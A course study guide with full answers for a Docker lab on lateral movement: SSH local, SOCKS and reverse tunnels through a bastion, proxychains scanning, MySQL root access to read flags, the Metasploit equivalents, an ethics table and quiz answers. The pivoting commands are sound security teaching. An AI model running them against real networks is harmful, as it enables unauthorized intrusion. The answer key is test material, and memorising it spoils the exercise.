# Week 9 Study Guide — Lateral Movement & Pivoting (full answers)

## 1. What this lab is

Two Docker bridges isolate the corporate internal segment from your attacker:

- **External segment** `172.23.0.0/24`: attacker `172.23.0.2`, bastion
  external `172.23.0.3`.
- **Internal segment** `172.24.0.0/24`: bastion internal `172.24.0.3`,
  internal-web `.4:80`, internal-db `.5:3306`, internal-flag `.6:8080`.

The **bastion** (`pivot-host`, Ubuntu OpenSSH) is the only host with an
interface on both segments — the linchpin that makes pivoting possible. The
attacker has no route to `172.24.0.x`; pivoting uses the bastion as a relay.
Credentials are deliberately fake: bastion `jump` / `jump3r!`, internal-db
root `int3rnal`.

**Launch:** `./start.sh` (choose 9), `LAB_WEEK=9 ./start.sh`, or
`make run-week9`; enter `week9-attacker` via `connect` or
`docker exec -it week9-attacker bash`. Host port `localhost:23022` maps to the
bastion SSH port 22 (internal IP `172.23.0.3:22` from attacker is used below).

## 2. Part 1 — Map and prove segmentation (answers)

```bash
hostname               # attacker
ping -c 2 172.23.0.3   # bastion: replies
ping -c 2 172.24.0.4   # internal-web: no route / 100% loss or timeout
ping -c 2 172.24.0.5   # internal-db: no route / timeout
ping -c 2 172.24.0.6   # internal-flag: no route / timeout
curl --connect-timeout 5 http://172.24.0.4
nmap -sn 172.24.0.0/24
```
**Reachability table:**
| Target | IP | Directly reachable from attacker? |
|---|---|---|
| bastion | `172.23.0.3` | **Yes** |
| internal-web | `172.24.0.4` | **No** (no route) |
| internal-db | `172.24.0.5` | **No** |
| internal-flag | `172.24.0.6` | **No** |

**Why can't the attacker reach `172.24.0.x`?** **B and D** — the attacker has
no network interface on the `172.24.0.0/24` segment and the two Docker bridges
are isolated from each other (there is no route/firewall forwarding between
them; it is not because hosts are powered off or a firewall rule actively
blocks HTTP).
`curl` error: connection timed out / "Failed to connect ... Couldn't connect
to server" (no route); `nmap -sn` finds no internal hosts. `hostname` inside
attacker is `attacker`.

## 3. Part 2 — SSH local port forward (answers)

A **local forward** `-L local_port:target_host:target_port` makes the attacker
listen locally and forwards through the SSH connection; the target name/IP is
resolved and connected **by sshd on the bastion**.
```bash
sshpass -p 'jump3r!' ssh -N -f \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -L 8080:172.24.0.4:80 jump@172.23.0.3
curl http://localhost:8080
# INTERNAL CORP PORTAL
```
**Did command return to prompt?** Yes — `-N` (no remote shell) and `-f`
(background) keep the tunnel running and return the prompt.
**Page title:** `INTERNAL CORP PORTAL`. This proves a local forward can reach
one internal port through the bastion.

**Hostname resolution:**
```bash
sshpass -p 'jump3r!' ssh -N -f -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -L 8082:internal-web:80 jump@172.23.0.3
curl http://localhost:8082
```
**Did `internal-web` resolve?** **Yes** — even though the attacker cannot
resolve it, the name is resolved **on the bastion**, because the bastion makes
the final connection to the target. Answer: **B**.
Stop test tunnels when done: `pkill -x ssh` (kills only ssh client processes).

## 4. Part 3 — Dynamic SOCKS forward + proxychains (answers)

```bash
sshpass -p 'jump3r!' ssh -N -f \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -D 1080 jump@172.23.0.3
```
This opens a SOCKS5 proxy on `127.0.0.1:1080` on the attacker; proxychains is
already configured (`/etc/proxychains4.conf`: `socks5 127.0.0.1 1080`).

```bash
proxychains curl http://172.24.0.4
proxychains curl http://internal-web
proxychains nmap -sT -Pn -p 80,3306,8080 172.24.0.4 172.24.0.5 172.24.0.6
```
**Both curl commands worked?** **Yes** — by IP and hostname (proxychains'
`proxy_dns` sends DNS through the proxy/bastion; even if local resolution is
used, the bastion resolves `internal-web`).

**Open ports through the pivot:**
| Host | Open port | Service |
|---|---|---|
| `172.24.0.4` | 80/tcp | HTTP (INTERNAL CORP PORTAL) |
| `172.24.0.5` | 3306/tcp | MySQL 8 |
| `172.24.0.6` | 8080/tcp | flag/health HTTP service |

```bash
proxychains mysql --skip-ssl -h 172.24.0.5 -u root -pint3rnal -e 'SHOW DATABASES;'
```
**Databases:** `information_schema`, `mysql`, `performance_schema`, `sys`,
**`corpdb`**.
**Bonus flag:**
```bash
proxychains mysql --skip-ssl -h 172.24.0.5 -u root -pint3rnal \
  -e 'SELECT * FROM corpdb.secrets;'
# FLAG{deep_dive_db_access}
```
`corpdb.employees` also holds 3 rows (Alice Adams CEO x1001, Bob Banter IT
Operations x1002, Carol Coffee Finance x1003).

## 5. Part 4 — Capture the flag (answers)

Via local forward:
```bash
sshpass -p 'jump3r!' ssh -N -f -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -L 8081:172.24.0.6:8080 jump@172.23.0.3
curl http://localhost:8081
# HTTP/1.0 200 OK
# FLAG{lateral_movement_success}
```
Via SOCKS:
```bash
proxychains curl http://172.24.0.6:8080
# FLAG{lateral_movement_success}
```
**Primary flag:** **`FLAG{lateral_movement_success}`**.
**How many SSH passwords did you type to reach all four internal targets?**
**One** — authenticate once to the bastion (`jump:jump3r!`); all internal
targets are reached through that single trust/tunnel. (This is the point of
pivoting.)

## 6. Part 5 — Reverse tunnel (concept answer)

```bash
sshpass -p 'jump3r!' ssh -N -f -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -R 9090:172.24.0.4:80 jump@172.23.0.3
```
`-L` listens on the **client/attacker** and forwards to a target reachable by
the SSH server (bastion). `-R` is the mirror: it listens on the **remote SSH
server (bastion)** port 9090 and forwards connections back through the tunnel
to `172.24.0.4:80` as seen from the client side. Here the bastion already
reaches `.4`, but `-R` is how a host with outbound access but no inbound access
exposes a service back to the client; with `GatewayPorts no` the listener binds
loopback on the bastion.

## 7. Part 6 — Metasploit connection (answers)

Without SSH, Metasploit pivots after a Meterpreter session on the dual-homed
bastion:
- **`ssh -L 8080:target:80`** ↔ **C** Meterpreter `portfwd` (single-port forward).
- **`ssh -D 1080` + proxychains** ↔ **A** `auxiliary/server/socks_proxy` +
  proxychains (SOCKS proxy for arbitrary tools).
- **"route internal subnet through bastion"** ↔ **B** `post/multi/manage/autoroute`
  (or `route add`), so framework modules can talk to `172.24.0.0/24` through
  session 1.

**Why is the dual-homed bastion the linchpin?** It is the only host with a foot
on both segments, so it can relay traffic from the attacker's network to
otherwise unroutable internal hosts; both SSH forwarding and Metasploit
autoroute depend on that dual-homed foothold.

## 8. Part 7 — Ethics (answers)
| Scenario | Legal? |
|---|---|
| Pivoting through a box you own in this Docker lab | **LEGAL** |
| Using `ssh -D` against a company server without permission | **ILLEGAL** |
| Running `autoroute` on a customer network named in your signed scope | **LEGAL** (within scope/RoE) |
| Tunneling into a former employer's network after you quit | **ILLEGAL** |
| Reporting a tunnel you accidentally found to the owner | **LEGAL/ethical** (responsible disclosure) |

**Accidentally reach out-of-scope subnet:** **B — stop, document it, and notify
the customer immediately.** Do not keep exploring, hide it, or pivot further.

## 9. Quick quiz — answers
1. **C** — `ssh -D` creates a SOCKS proxy.
2. **B** — attacker has no route to `172.24.0.0/24`.
3. **B** — target IP is resolved/connected from the bastion.
4. **B** — `autoroute` adds a route so the internal subnet is reachable through
   a session.
5. **True** — internal hosts are Linux stand-ins, but pivoting/tunnelling
   concepts transfer to Windows/AD environments.

## 10. Automated answer extraction
```bash
./scripts/solve-labs 9
```
The solver starts the stack, confirms direct internal access fails, starts an
SSH local forward and SOCKS proxy, fetches the portal title and both flags,
runs proxychains MySQL/SELECT, cleans up SSH processes, and writes
`answers/week9.json`.
